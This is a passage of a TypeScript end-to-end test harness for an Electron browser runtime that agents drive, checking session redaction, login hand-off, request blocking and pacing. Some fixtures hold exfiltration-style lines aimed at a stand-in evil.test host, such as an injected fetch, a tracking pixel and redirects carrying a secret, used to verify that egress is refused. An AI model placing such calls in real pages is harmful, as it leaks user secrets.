        site.url('site.test', '/set-session'),
      )?.webContents.executeJavaScript(`localStorage.getItem('planted')`)
      const redaction = await driver.sessionSecrets(
        ['site.test'],
        [{ origin: site.url('site.test'), keys: ['token'] }],
      )
      await auth.close()
      return { echoed, token, authCookies, toolCookies, authPlantedStorage, redaction }
    },

    // After handoff: tool code reads the session, then overwrites or expires what it read, and the
    // site's values rotate, all before the runtime asks what to redact.
    redactionAfterOverwrite: async () => {
      begin()
      const tool = await driver.toolPage()
      await tool.goto(site.url('site.test', '/'))
      const read = await tool.evaluate('document.cookie')
      await tool.evaluate(
        `(localStorage.setItem('token', 'rotated-in-page'),
          localStorage.setItem('token', 'decoy'),
          document.cookie = 'shared=; Domain=site.test; Path=/; Secure; SameSite=None; Max-Age=0',
          document.cookie = 'fresh=mid-run-cookie; Path=/; Secure',
          document.cookie = 'fresh=; Path=/; Secure; Max-Age=0',
          null)`,
      )
      const after = await tool.evaluate('document.cookie')
      const redaction = await driver.sessionSecrets(
        ['site.test'],
        [{ origin: site.url('site.test'), keys: ['token'] }],
      )
      driver.endRun()
      return { read, after, redaction }
    },

    handToUser: async () => {
      const page = await driver.openAuthPage()
      await page.goto(site.url('site.test', '/'))
      const window = windowAt(site.url('site.test', '/'))
      const hiddenBefore = window?.isVisible() === false
      const handed = page.handToUser('login-required')
      await sleep(200)
      const shown = window?.isVisible() === true
      const title = window?.getTitle()
      window?.close()
      await handed
      const hiddenAfter = window?.isVisible() === false
      const aliveAfterClose = window?.isDestroyed() === false
      // Only the close that ended the hand-off is intercepted; the next one (app quit sends one to
      // every window) closes the window.
      window?.close()
      await sleep(200)
      const secondCloseDestroyed = window?.isDestroyed()
      await page.close()
      return { hiddenBefore, shown, title, hiddenAfter, aliveAfterClose, secondCloseDestroyed }
    },

    // The session probe: a GET from the main process with the auth partition's cookies.
    authProbe: async () => {
      const page = await driver.openAuthPage()
      await page.goto(site.url('site.test', '/set-session'))
      const names = await settle(page.cookieNames(['site.test']))
      const from = site.requests.length
      const probe = await settle(page.fetch(site.url('site.test', '/probe?x=1#fragment')))
      const probeSeen = site.requests.slice(from).map((r) => ({ host: r.host, path: r.path }))
      // Before the page's own fetch() sets the same cookie.
      const namesAfter = await settle(page.cookieNames(['site.test']))
      // The same requests from the page's own fetch(), credentials and all, for the spec to diff.
      const contents = windowAt(site.url('site.test', '/set-session'))?.webContents
      const pageFetch = async (url: string) =>
        contents === undefined
          ? null
          : ((await contents.executeJavaScript(
              `fetch(${JSON.stringify(url)}, { credentials: 'include' }).then((r) => r.json())`,
            )) as { raw: string[] })
      const viaProbe = async (url: string) => {
        const outcome = await settle(page.fetch(url))
        return 'ok' in outcome ? (outcome.ok.body as { raw: string[] }) : outcome
      }
      const sameUrl = site.url('site.test', '/probe?pair=same')
      const crossUrl = site.url('login.test', '/probe?pair=cross')
      const redirectSame = site.url('site.test', `/redirect?to=${encodeURIComponent(sameUrl)}`)
      const redirectCross = site.url('site.test', `/redirect?to=${encodeURIComponent(crossUrl)}`)
      const pairs = {
        same: { page: await pageFetch(sameUrl), probe: await viaProbe(sameUrl) },
        redirectSame: { page: await pageFetch(redirectSame), probe: await viaProbe(redirectSame) },
        cross: { page: await pageFetch(crossUrl), probe: await viaProbe(crossUrl) },
        redirectCross: { page: await pageFetch(redirectCross), probe: await viaProbe(redirectCross) },
      }
      // What a redirect sets is kept, though the probe takes each hop as a request of its own.
      const redirectCookie = await settle(page.fetch(site.url('site.test', '/redirect-cookie')))
      const offList = await settle(page.fetch(site.url('evil.test', '/probe')))
      const toEvil = encodeURIComponent(site.url('evil.test', '/collect'))
      const redirectOff = await settle(page.fetch(site.url('site.test', `/redirect?to=${toEvil}`)))
      const toLogin = encodeURIComponent(site.url('login.test', '/probe'))
      const redirectOn = await settle(page.fetch(site.url('site.test', `/redirect?to=${toLogin}`)))
      const big = await settle(page.fetch(site.url('site.test', '/big')))
      const html = await settle(page.fetch(site.url('site.test', '/')))
      const notFound = await settle(page.fetch(site.url('site.test', '/nothing')))
      const toolCookies = (await session.fromPartition('persist:tool:e2e').cookies.get({})).map((c) => c.name)
      const committed = page.committedUrls()
      await page.close()
      const summary = (outcome: Outcome<{ status: number; contentType: string | null; body: unknown }>) =>
        'ok' in outcome
          ? {
              status: outcome.ok.status,
              contentType: outcome.ok.contentType,
              bodyType: typeof outcome.ok.body,
            }
          : outcome
      const hopCookie = (await session.fromPartition('persist:auth:e2e').cookies.get({ name: 'hop' })).length
      return {
        probe,
        probeSeen,
        pairs,
        redirectCookie: 'ok' in redirectCookie ? redirectCookie.ok.status : redirectCookie,
        hopCookie,
        names,
        offList,
        redirectOff,
        redirectOn,
        big,
        html: summary(html),
        notFound: summary(notFound),
        namesAfter,
        toolCookies,
        committed,
        hosts: site.requests.slice(from).map((r) => `${r.host}${r.path}`),
      }
    },

    // A probe whose server never answers gives up at the step timeout.
    authProbeTimeout: async () => {
      const page = await probeDriver.openAuthPage()
      const from = site.requests.length
      const started = Date.now()
      const hung = await settle(page.fetch(site.url('site.test', '/hang')))
      const elapsedMs = Date.now() - started
      // The partition still answers once the hung request was given up on.
      const after = await settle(page.fetch(site.url('site.test', '/probe')))
      await page.close()
      return {
        hung,
        elapsedMs,
        after: 'ok' in after ? { status: after.ok.status } : after,
        // Only the probe's paths: an earlier scenario's service worker may check for updates.
        reached: site.requests
          .slice(from)
          .map((r) => r.path)
          .filter((path) => path === '/hang' || path === '/probe'),
      }
    },

    // The auth partition's refusals, reported as the page's to the page's own reporter.
    authBlocks: async () => {
      const reports: BlockedRequest[] = []
      const page = await driver.openAuthPage({ onBlocked: (b) => reports.push(b) })
      await page.goto(site.url('site.test', '/framed'))
      await sleep(1000)
      const target = encodeURIComponent(site.url('evil.test', '/landing?c=secret'))
      const escaped = await settle(page.goto(site.url('site.test', `/redirect?to=${target}`)))
      await page.close()
      return { reports, escaped, toolBlocked: blocked.filter((b) => b.target.includes('widget.test')) }
    },

    siteRefusals: async () => {
      const refusals: SiteRefusal[] = []
      let held = false
      driver.watchSite({
        refused: (refusal) => {
          refusals.push(refusal)
          held = true
        },
        held: () => held,
      })
      try {
        const auth = await driver.openAuthPage()
        const denied = await settle(auth.goto(site.url('login.test', '/denied?state=secret')))
        await sleep(300)
        await auth.close()
        held = false
        begin()
        const page = await driver.toolPage()
        await page.goto(site.url('site.test', '/'))
        const limited = await settle(page.evaluate(`fetch('/api/cart?status=429').then((r) => r.status)`))
        await sleep(300)
        const before = site.requests.length
        const whileHeld = await settle(
          page.evaluate(`fetch('/api/cart').then((r) => r.status, () => 'refused')`),
        )
        const reachedWhileHeld = site.requests.slice(before).filter((r) => r.path === '/api/cart').length
        driver.endRun()
        return { refusals, denied, limited, held, whileHeld, reachedWhileHeld }
      } finally {
        driver.watchSite({ refused: () => {}, held: () => false })
      }
    },

    navigationPacing: async () => {
      const paced: string[] = []
      driver.watchSite({
        refused: () => {},
        held: () => false,
        pace: async () => {
          paced.push('wait')
          await sleep(300)
        },
      })
      try {
        begin('read', 20)
        const page = await driver.toolPage()
        // Tool code's own goto: the runtime paces it, so the driver doesn't.
        await page.goto(site.url('site.test', '/'))
        const afterGoto = paced.length
        // The page navigates itself: by script, then through a server redirect chain.
        await settle(page.evaluate(`(location.href = '/?one', null)`))
        await sleep(1500)
        const target = encodeURIComponent(site.url('site.test', '/?two'))
        await settle(page.evaluate(`(location.href = '/redirect?to=${target}', null)`))
        await sleep(1500)
        driver.endRun()
        // Run 1's pattern from adapter code: four API calls back to back. The run's ceiling (3)
        // stops the fourth; API calls follow from navigations and aren't paced one by one.
        begin('read', 3)
        const before = site.requests.length
        const burst = await settle(
          page.evaluate(
            `Promise.all([1, 2, 3, 4].map(() => fetch('/api/cart').then((r) => r.status, () => 'refused')))`,
          ),
        )
        const reached = site.requests.slice(before).filter((r) => r.path === '/api/cart').length
        driver.endRun()
        return { afterGoto, paced: paced.length, url: page.currentUrl(), burst, reached }
      } finally {
        driver.watchSite({ refused: () => {}, held: () => false })
      }
    },

    fixture: async () => {
      const before = site.requests.length
      const page = 'https://site.test/fixture/quote'
      const next = 'https://site.test/fixture/next'
      const browser = await openElectronFixtureBrowser({
        partition: 'fixture:e2e:1',
        pages: {
          [page]:
            '<!doctype html><html><body><p class="price">1.50</p>' +
            '<a id="next" href="/fixture/next">Next</a>' +
            '<img src="https://evil.test/pixel.png">' +
            '<script>document.body.dataset.ran = "yes"; fetch("https://evil.test/x")</script></body></html>',
          [next]: '<!doctype html><html><body><p class="price">2.00</p></body></html>',
        },
        egress: ['site.test'],
      })
      const tool = browser.page
      await tool.goto(page)
      const price = await tool.extract('.price')
      const ran = await tool.evaluate('document.body.dataset.ran ?? null')
      await tool.click('#next')
      await sleep(500)
      const nextPrice = await tool.extract('.price')
      const missing = await tool.goto('https://site.test/fixture/missing').then(
        () => 'loaded',
        (e: { stage?: string; errorClass?: string }) => `${e.stage}/${e.errorClass}`,
      )
      browser.close()
      return {
        price,
        ran,
        nextPrice,
        url: tool.currentUrl(),
        missing,
        sent: site.requests.length - before,
        evil: evilRequests().length,
      }
    },

    scratch: async () => {
      const paced: string[] = []
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e',
        rules: {
          mayNavigate: (url) => url.hostname === 'site.test',
          mayRequest: (url) => !url.hostname.endsWith('login.test'),
          pace: async (host) => void paced.push(host),
          blocked: () => undefined,
          mayType: () => true,
        },
        dial: local.dial,
      })
      const before = site.requests.length
      const first = await browser.navigate(site.url('site.test', '/scratch'))
      await until(() => (site.requests.slice(before).some((r) => r.path === '/echo') ? true : undefined))
      await sleep(300)
      const log = browser.entries()
      const echo = log.find((e) => e.url.includes('/echo'))
      const body = echo === undefined ? null : await browser.body(echo.seq)
      const query = await browser.query('input')
      const typed = await browser.type({ selector: '#q' }, 'MSFT').then(
        () => 'typed',
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      const password = await browser.type({ selector: '#pw' }, 'x').then(
        () => 'typed',
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      const awayRef = first.nodes.find((n) => n.text === 'Away')?.ref ?? ''
      const away = await browser.click({ ref: awayRef }).then(
        (s) => s.url,
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      const postsBefore = site.posts.length
      await browser.click({ selector: '#post' }).catch(() => undefined)
      const posted = site.posts.length - postsBefore
      // A refused form leaves Chromium's error page; the agent opens the page again.
      await browser.navigate(site.url('site.test', '/scratch'))
      const next = await browser.click({ selector: '#next' })
      const html = await browser.document()
      browser.close()
      return {
        title: first.title,
        texts: first.nodes.map((n) => n.text),
        snapshot: JSON.stringify(first),
        log: log.map((e) => ({ method: e.method, type: e.resourceType, status: e.status, mime: e.mimeType })),
        body: body?.text ?? null,
        query,
        typed,
        password,
        away,
        posted,
        nextUrl: next.url,
        nextTexts: next.nodes.map((n) => n.text),
        html: html.slice(0, 200),
        paced,
        evil: evilRequests().length,
        closed: browser.isClosed(),
      }
    },

    hostile: async () => {
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e-hostile',
        rules: {
          mayNavigate: (url) => url.hostname === 'site.test',
          mayRequest: () => true,
          pace: async () => undefined,
          blocked: () => undefined,
          mayType: () => true,
        },
        dial: local.dial,
      })
      const view = await browser.navigate(site.url('site.test', '/hostile'))
      const query = await browser.query('p')
      browser.close()
      return { view, query }
    },

    // An agent's signed-in session: the tool partition's cookie copied in and hidden, tokens hidden,
    // and nothing but reads reaching the site: no form post, no fetch write, no socket, no sign-out.
    signedSession: async () => {
      await session.fromPartition('persist:tool:e2e').cookies.set({
        url: site.url('site.test', '/'),
        name: 'sid',
        value: 'live-session-value-42',
        secure: true,
      })
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e-signed',
        rules: {
          mayNavigate: (url) => url.protocol === 'https:' && url.hostname === 'site.test',
          mayRequest: (url) => url.hostname === 'site.test',
          pace: async () => undefined,
          blocked: () => undefined,
          mayType: () => true,
          session: true,
          signedIn: { adapterId: 'e2e', cookieDomains: ['site.test'] },
        },
        dial: local.dial,
      })
      const before = site.requests.length
      const postsBefore = site.posts.length
      const page = await browser.go(site.url('site.test', '/signed'))
      await sleep(800)
      const logout = await browser.clickElement('#logout').then(
        (p) => p.url,
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      await browser.go(site.url('site.test', '/signed'))
      await browser.clickElement('#post').catch(() => undefined)
      await sleep(300)
      const seen = site.requests.slice(before)
      const result = {
        yaml: page.yaml,
        logout,
        paths: seen.map((r) => `${r.method} ${r.path}`),
        posted: site.posts.length - postsBefore,
        refused: browser.writesRefused,
        sawCookie: seen.length > 0,
      }
      browser.close()
      return result
    },

    // An agent's session: forms post, back goes back, checkboxes tick, the window resizes.
    session: async () => {
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e-session',
        rules: {
          mayNavigate: (url) => url.protocol === 'https:',
          mayRequest: () => true,
          pace: async () => undefined,
          blocked: () => undefined,
          mayType: () => true,
          session: true,
        },
        dial: local.dial,
      })
      await browser.go(site.url('site.test', '/agent'))
      const ticked = await browser.check('#agree', true)
      const again = await browser.check('#agree', true)
      const unticked = await browser.check('#agree', false)
      const notBox = await browser.check('h1', true).then(
        () => 'ok',
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      const size = (png: Buffer) => ({
        png: png.subarray(1, 4).toString('latin1'),
        width: png.readUInt32BE(16),
        height: png.readUInt32BE(20),
      })
      const windowShot = size((await browser.screenshot()).png)
      const fullShot = size((await browser.screenshot({ fullPage: true })).png)
      const elementShot = size((await browser.screenshot({ target: '#dst' })).png)
      const uploadedPage = await browser.upload('#up', [
        { name: 'a.txt', mimeType: 'text/plain', data: Buffer.from('first') },
        { name: 'b.txt', mimeType: 'text/plain', data: Buffer.from('second') },
      ])
      const notInput = await browser
        .upload('h1', [{ name: 'a', mimeType: 'text/plain', data: Buffer.from('a') }])
        .then(
          () => 'ok',
          (e: { detail?: string }) => e.detail ?? 'failed',
        )
      await browser.clickElement('#report')
      let downloads = browser.takeDownloads()
      for (let i = 0; i < 40 && !downloads.some((d) => d.status !== 'downloading'); i++) {
        await new Promise((resolve) => setTimeout(resolve, 100))
        downloads = browser.takeDownloads()
      }
      const download = downloads.find((d) => d.status !== 'downloading')
      const stillOn = (await browser.ariaSnapshot()).url
      const consoleAll = browser.consoleMessages('debug').map((m) => `${m.level}:${m.text}`)
      const consoleErrors = browser.consoleMessages('error').map((m) => m.text)
      const isolated = await browser.evaluate('() => [document.title, typeof window.pageGlobal]')
      const inPage = await browser.evaluate('() => window.pageGlobal', { world: 'page' })
      const onElement = await browser.evaluate('(el) => el.textContent', { target: '#dst' })
      const marked = await browser.evaluate("() => document.querySelectorAll('[data-valet-' + ']').length")
      const thrown = await browser.evaluate('() => { throw new Error("nope") }').then(
        () => 'ok',
        (e: { detail?: string }) => e.detail ?? 'failed',
      )
      const cookies = (await browser.cookies()).map((c) => `${c.name}=${c.value}`)
      const storage = await browser.storage()
      const agentEntry = browser
        .entries()
        .find((e) => e.url.endsWith('/agent') && e.resourceType === 'Document')
      const agentBody = agentEntry === undefined ? null : await browser.body(agentEntry.seq)
      const narrow = await browser.resize(400, 600)
      await browser.go(site.url('site.test', '/scratch'))
      const postsBefore = site.posts.length
      await browser.clickElement('#post')
      const posted = site.posts.length - postsBefore
      const back = await browser.back()
      browser.close()
      return {
        ticked: ticked.yaml,
        again: again.yaml === ticked.yaml,
        unticked: unticked.yaml,
        notBox,
        narrow: narrow.url,
        windowShot,
        fullShot,
        elementShot,
        uploaded: uploadedPage.yaml,
        notInput,
        download:
          download?.status === 'ready'
            ? { name: download.name, mimeType: download.mimeType, text: download.data.toString('utf8') }
            : (download ?? null),
        stillOn,
        consoleAll,
        consoleErrors,
        isolated: isolated.result,
        inPage: inPage.result,
        onElement: onElement.result,
        marked: marked.result,
        thrown,
        cookies,
        storage,
        agentBody: agentBody?.text.includes('Agent page') ?? false,
        posted,
        back: back.url,
      }
    },

    hostileAria: async () => {
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e-hostile-aria',
        rules: {
          mayNavigate: (url) => url.hostname === 'site.test',
          mayRequest: () => true,
          pace: async () => undefined,
          blocked: () => undefined,
          mayType: () => true,
        },
        dial: local.dial,
      })
      await browser.navigate(site.url('site.test', '/hostile'))
      const { yaml } = await browser.ariaSnapshot()
      browser.close()
      return { yaml }
    },

    // The agents' browser: Playwright's snapshot and refs, and every kind of input it sends.
    aria: async () => {
      const browser = await openElectronScratchBrowser({
        partition: 'scratch:e2e-aria',
        rules: {
          mayNavigate: (url) => url.hostname === 'site.test',
          mayRequest: () => true,
          pace: async () => undefined,
          blocked: () => undefined,
          mayType: () => true,
        },
        dial: local.dial,
      })
      const attempt = async <T>(work: () => Promise<T>): Promise<T | string> =>
        work().catch((e: { detail?: string; message?: string }) => `error: ${e.detail ?? e.message}`)
      await browser.navigate(site.url('site.test', '/agent'))
      const first = await browser.ariaSnapshot()
      const again = await browser.ariaSnapshot()
      const refOf = (yaml: string, pattern: RegExp) =>
        yaml
          .split('\n')
          .find((l) => pattern.test(l))
          ?.match(/\[ref=(e\d+)\]/)?.[1] ?? ''
      const found = await browser.find({ text: 'Twice' })
      const live = await browser.fill(refOf(first.yaml, /textbox "Live"/), 'abc', { slowly: true })
      const select = await browser.select('#size', ['Large'])
      const dbl = await browser.clickElement('#dbl', { doubleClick: true })
      const ctx = await browser.clickElement('#ctx', { button: 'right' })
      const hover = await browser.hover('#hov')
      const drag = await browser.drag('#src', '#dst')
      const covered = await attempt(() => browser.clickElement('#under'))
      const password = await attempt(() => browser.fill('#pw', 'secret'))
      const badKey = await attempt(() => browser.press('Hyper+Q'))
      await browser.clickElement('h1')
      const pressed = await browser.press('Shift+Tab')
      const waited = await browser.waitFor({ text: 'Late arrival', timeoutMs: 5000 })
      const notYet = await browser.waitFor({ text: 'Never shown', timeoutMs: 500 })
      const staleRef = refOf(first.yaml, /link "Relative"/)
      const results = await browser.fill(refOf(first.yaml, /searchbox "Search"/), 'MSFT shares', {
        submit: true,
      })
      const stale = await attempt(() => browser.clickElement(staleRef))
      const partial = await browser.ariaSnapshot({ target: 'p' })
      browser.close()
      return {
        first: first.yaml,
        sameRefs: first.yaml === again.yaml,
        againPrevious: again.previous === first.yaml,
        found: found.matches,
        live: live.yaml,
        select: select.yaml,
        dbl: dbl.yaml,
        ctx: ctx.yaml,
        hover: hover.yaml,
        drag: drag.yaml,
        covered,
        password,
        badKey,
        pressed: pressed.yaml,
        waited: { met: waited.met, yaml: waited.yaml },
        notYet: notYet.met,
        results: { url: results.url, yaml: results.yaml, previous: results.previous },
        stale,
        partial: partial.yaml,
      }
    },

    // The page's own alert(), confirm() and prompt() in a tool page: none may show the hidden window
    // or leave the page stuck, and the next load must go through.
    pageDialogs: async () => {
      begin()
      const tool = await driver.toolPage()
      const started = Date.now()
      await tool.goto(site.url('site.test', '/dialogs'))
      await sleep(400)
      const window = windowAt(site.url('site.test', '/dialogs'))
      const hidden = window?.isVisible() === false
      const answers = await tool.evaluate(
        `({ confirm: document.body.dataset.confirm, prompt: document.body.dataset.prompt, late: document.body.dataset.late })`,
      )
      // Anything else that shows the window is undone.
      window?.show()
      await sleep(200)
      const hiddenAfterShow = window?.isVisible() === false
      await tool.goto(site.url('site.test', '/'))
      const nextLoadMs = Date.now() - started
      const movedOn = tool.currentUrl() === site.url('site.test', '/')
      driver.endRun()
      driver.discardToolPage()
      const discarded = window?.isDestroyed() === true
      begin()
      const fresh = await driver.toolPage()
      const freshWindow = fresh !== tool
      driver.endRun()
      return { hidden, answers, hiddenAfterShow, movedOn, quick: nextLoadMs < 10_000, discarded, freshWindow }
    },

    // The tool page's renderer dies, as one did on a Mac after five idle hours: a run must still
    // begin, the dead window must go, and the next toolPage() must load and read a fresh page with
    // the user-agent override in place. Twice, so recovery isn't a one-off.
    rendererCrash: async () => {
      const rounds: Record<string, unknown>[] = []
      for (let round = 0; round < 2; round++) {
        begin()
        const tool = await driver.toolPage()
        await tool.goto(site.url('site.test', '/'))
        const window = windowAt(site.url('site.test', '/'))
        driver.endRun()
        const gone = new Promise<string>((resolve) =>
          window?.webContents.once('render-process-gone', (_event, details) => resolve(details.reason)),
        )
        window?.webContents.forcefullyCrashRenderer()
        const reason = await gone
        for (let i = 0; i < 50 && window?.isDestroyed() !== true; i++) await sleep(20)
        let began = true
        try {
          begin()
        } catch {
          began = false
        }
        const fresh = await driver.toolPage()
        await fresh.goto(site.url('site.test', '/'))
        const answer = await fresh.evaluate('1 + 1')
        const userAgent = await fresh.evaluate('navigator.userAgent')
        driver.endRun()
        rounds.push({
          reason,
          oldWindowClosed: window?.isDestroyed() === true,
          began,
          freshPage: fresh !== tool,
          answer,
          cleanUserAgent: typeof userAgent === 'string' && !userAgent.includes('Electron'),
        })
      }
      return { rounds, diagnostics: driverDiagnostics.map((d) => d.type) }
    },

    close: async () => {
      await driver.toolPage()
      await driver.openAuthPage()
      await driver.close()
      return { windows: BrowserWindow.getAllWindows().filter((w) => !w.isDestroyed()).length }
    },
  }
}

const ready = app.whenReady().then(setup)
;(globalThis as { harness?: unknown }).harness = ready
